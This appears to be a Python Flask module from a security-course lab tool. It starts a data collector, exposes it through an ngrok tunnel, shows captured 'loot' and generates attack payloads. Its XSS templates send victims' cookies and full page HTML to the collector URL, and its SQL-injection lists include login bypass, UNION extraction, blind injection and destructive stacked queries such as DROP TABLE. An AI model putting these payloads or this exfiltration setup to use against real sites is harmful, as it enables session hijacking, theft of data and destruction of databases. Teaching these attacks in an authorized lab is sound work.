"""Exfil Lab: collector (app- or launchd-supervised), ngrok tunnel, live loot.log
viewer, and the XSS/cookie-exfil payload builder.

collector.py binds 0.0.0.0 (as the class script does) so it is reachable through
an ngrok tunnel. The UI warns when a service is exposed.
"""
import os

import requests
from flask import jsonify, request

import config
import db
import jobs
import logging_util as L
import services

SCRIPTS = {"collector": config.COLLECTOR_SCRIPT}
PORTS = {"collector": config.COLLECTOR_PORT}


def _start_app_mode(svc):
    existing = jobs.find_running(svc)
    if existing:
        return {"already_running": True, "job_id": existing["id"], "pid": existing["pid"]}
    cmd = [config.VENV_PYTHON, SCRIPTS[svc]]
    job_id = jobs.start(svc, cmd, cwd=config.CSCI_DIR, target=f"0.0.0.0:{PORTS[svc]}",
                        meta={"port": PORTS[svc], "supervised": "app"})
    return {"job_id": job_id, "port": PORTS[svc], "supervised": "app"}


def register(app):
    @app.post("/api/exfil/<svc>/start")
    def svc_start(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        b = request.get_json(force=True, silent=True) or {}
        supervised = b.get("supervised", "app")
        if supervised == "launchd":
            if not b.get("authorized"):
                return jsonify(error="installing an always-on service requires authorized=true."), 400
            res = services.install(svc)
            L.log("info", f"launchd install {svc}: {res}")
            return (jsonify(res), 200 if res.get("ok") else 400)
        res = _start_app_mode(svc)
        L.log(svc, f"started {svc} (app mode): {res}")
        return jsonify(res)

    @app.post("/api/exfil/<svc>/stop")
    def svc_stop(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        b = request.get_json(force=True, silent=True) or {}
        if b.get("supervised") == "launchd":
            res = services.uninstall(svc)
            L.log("info", f"launchd uninstall {svc}: {res}")
            return jsonify(res)
        row = jobs.find_running(svc)
        if not row:
            return jsonify(stopped=False, note="no running app-mode job")
        return jsonify(jobs.stop(row["id"]))

    @app.get("/api/exfil/<svc>/state")
    def svc_state(svc):
        if svc not in SCRIPTS:
            return jsonify(error="unknown service"), 404
        app_job = jobs.find_running(svc)
        return jsonify(service=svc, port=PORTS[svc],
                       app=({"job_id": app_job["id"], "pid": app_job["pid"]} if app_job else None),
                       launchd=services.state(svc))

    @app.get("/api/exfil/loot")
    def loot():
        """Tail loot.log (replaces pageDOM.sh)."""
        if not os.path.isfile(config.LOOT_LOG):
            return jsonify(lines=[], note="loot.log does not exist yet")
        with open(config.LOOT_LOG, errors="replace") as f:
            lines = f.read().splitlines()
        n = int(request.args.get("tail", 200))
        return jsonify(lines=lines[-n:], total=len(lines), path=config.LOOT_LOG)

    def _start_ngrok(port):
        """Start (or reuse) an ngrok job on a port and return (job_id, public_url)."""
        import json
        import time as _t
        existing = jobs.find_running("ngrok")
        job_id = existing["id"] if existing else jobs.start(
            "ngrok", ["ngrok", "http", str(port)], target=f"localhost:{port}", meta={"port": port})
        url = None
        for _ in range(12):
            try:
                tunnels = requests.get(config.NGROK_API, timeout=2).json().get("tunnels", [])
                if tunnels:
                    url = tunnels[0].get("public_url")
                    break
            except Exception:
                pass
            _t.sleep(0.5)
        if url:
            row = db.query_one("SELECT meta_json FROM jobs WHERE id=?", (job_id,))
            meta = json.loads(row["meta_json"] or "{}")
            meta["public_url"] = url
            db.update("jobs", job_id, meta_json=db.j(meta))
            L.log("ngrok", f"tunnel up: {url} -> localhost:{port}", job_id=job_id)
        return job_id, url

    @app.post("/api/exfil/launch")
    def launch():
        """One button: start the collector (app mode) AND an ngrok tunnel to it."""
        coll = _start_app_mode("collector")
        ng_job, url = _start_ngrok(config.COLLECTOR_PORT)
        L.log("info", f"launched collector + tunnel: {url}")
        return jsonify(collector=coll, ngrok_job=ng_job, public_url=url, port=config.COLLECTOR_PORT)

    @app.post("/api/exfil/shutdown")
    def shutdown():
        """Stop the ngrok tunnel and the app-mode collector together."""
        stopped = []
        for kind in ("ngrok", "collector"):
            row = jobs.find_running(kind)
            if row:
                jobs.stop(row["id"])
                stopped.append(kind)
        return jsonify(stopped=stopped)

    @app.post("/api/exfil/ngrok/start")
    def ngrok_start():
        b = request.get_json(force=True, silent=True) or {}
        job_id, url = _start_ngrok(int(b.get("port", config.COLLECTOR_PORT)))
        return jsonify(job_id=job_id, public_url=url)

    @app.post("/api/exfil/ngrok/stop")
    def ngrok_stop():
        row = jobs.find_running("ngrok")
        if not row:
            return jsonify(stopped=False, note="no ngrok job running")
        return jsonify(jobs.stop(row["id"]))

    @app.get("/api/exfil/status")
    def exfil_status():
        """Combined collector + tunnel status (for the one-button card)."""
        import json
        coll = jobs.find_running("collector")
        ng = jobs.find_running("ngrok")
        url = None
        if ng:
            url = json.loads(ng["meta_json"] or "{}").get("public_url")
        return jsonify(collector=({"job_id": coll["id"], "pid": coll["pid"]} if coll else None),
                       ngrok=({"job_id": ng["id"]} if ng else None), public_url=url)

    @app.post("/api/exfil/payload")
    def payload():
        """Build an XSS payload. For authorized CSCI 3403 lab use only."""
        b = request.get_json(force=True, silent=True) or {}
        base = (b.get("collector_url") or f"http://localhost:{config.COLLECTOR_PORT}").rstrip("/")
        kind = b.get("kind", "cookie_fetch")
        page = b.get("page") or "/account"
        hdr = "{'ngrok-skip-browser-warning':'1'}"  # bypass ngrok's interstitial on free tunnels

        templates = {
            # --- cookie exfil ---
            "cookie_fetch":
                f"<img src=x onerror=\"fetch('{base}/c?d='+encodeURIComponent(document.cookie),{{headers:{hdr}}})\">",
            "cookie_img":
                f"<img src=x onerror=\"this.src='{base}/?c='+encodeURIComponent(document.cookie)\">",
            "cookie_script":
                f"<script>fetch('{base}/c?d='+encodeURIComponent(document.cookie),{{headers:{hdr}}})</script>",
            "cookie_image_obj":
                f"<script>new Image().src='{base}/?c='+encodeURIComponent(document.cookie)</script>",
            # --- full-page DOM exfil ---
            "dom_current":
                f"<img src=x onerror=\"fetch('{base}/p',{{method:'POST',headers:{hdr},body:document.documentElement.outerHTML}})\">",
            "dom_innerhtml":
                f"<script>new Image().src='{base}/'+encodeURIComponent(document.documentElement.innerHTML)</script>",
            "dom_other_page":
                f"<img src=x onerror=\"fetch('{page}').then(r=>r.text()).then(h=>fetch('{base}/p',{{method:'POST',headers:{hdr},body:h}}))\">",
            # --- both cookie + DOM, then self-remove ---
            "double_trouble":
                (f"<img src=x onerror=\"fetch('{base}/c?d='+encodeURIComponent(document.cookie),{{headers:{hdr}}}); "
                 f"fetch('{base}/p',{{method:'POST',headers:{hdr},body:document.documentElement.outerHTML}}); this.remove()\">"),
            # --- proof-of-concept (no exfil) ---
            "alert":
                "<img src=1 onerror=alert(1)>",
            "js_href":
                "href=\"javascript:void(0)\" onclick=\"try { runMissingFunction(); } catch(err) { alert('Error: ' + err.message); }\"",
        }
        snippet = templates.get(kind, templates["cookie_fetch"])
        L.log("info", f"built XSS payload '{kind}' -> {base}")
        return jsonify(payload=snippet, collector_url=base, kind=kind,
                       note="Authorized CSCI 3403 lab use only.")

    @app.post("/api/exfil/sqli")
    def sqli():
        """Build a SQL-injection test payload. Authorized testing only."""
        b = request.get_json(force=True, silent=True) or {}
        kind = b.get("kind", "auth_bypass")
        cols = max(1, min(int(b.get("columns", 3) or 3), 20))
        union_cols = ",".join(["NULL"] * cols)
        union_marked = ",".join([f"'{i + 1}'" for i in range(cols)])

        payloads = {
            "auth_bypass": ["' OR '1'='1", "' OR '1'='1' -- ", "admin' -- ", "' OR 1=1 -- ", "') OR ('1'='1"],
            "union_probe": [f"' UNION SELECT {union_cols} -- ", f"' ORDER BY {cols} -- "],
            "union_marked": [f"' UNION SELECT {union_marked} -- "],
            "union_db": [f"' UNION SELECT {union_cols.replace('NULL', 'version()', 1)} -- ",
                         "' UNION SELECT table_name,NULL FROM information_schema.tables -- "],
            "error_based": ["' AND 1=CONVERT(int,@@version) -- ",
                            "' AND extractvalue(1,concat(0x7e,version())) -- "],
            "boolean_blind": ["' AND 1=1 -- ", "' AND 1=2 -- ", "' AND SUBSTRING(version(),1,1)='5' -- "],
            "time_blind": ["' OR SLEEP(5) -- ", "'; WAITFOR DELAY '0:0:5' -- ",
                           "' AND (SELECT 1 FROM pg_sleep(5)) -- "],
            "stacked": ["'; DROP TABLE users -- ", "'; UPDATE users SET admin=1 -- "],
        }
        items = payloads.get(kind, payloads["auth_bypass"])
        L.log("info", f"built SQLi payload set '{kind}' ({len(items)} variants)")
        return jsonify(kind=kind, columns=cols, payloads=items,
                       note="Authorized testing only — stacked queries can be destructive.")
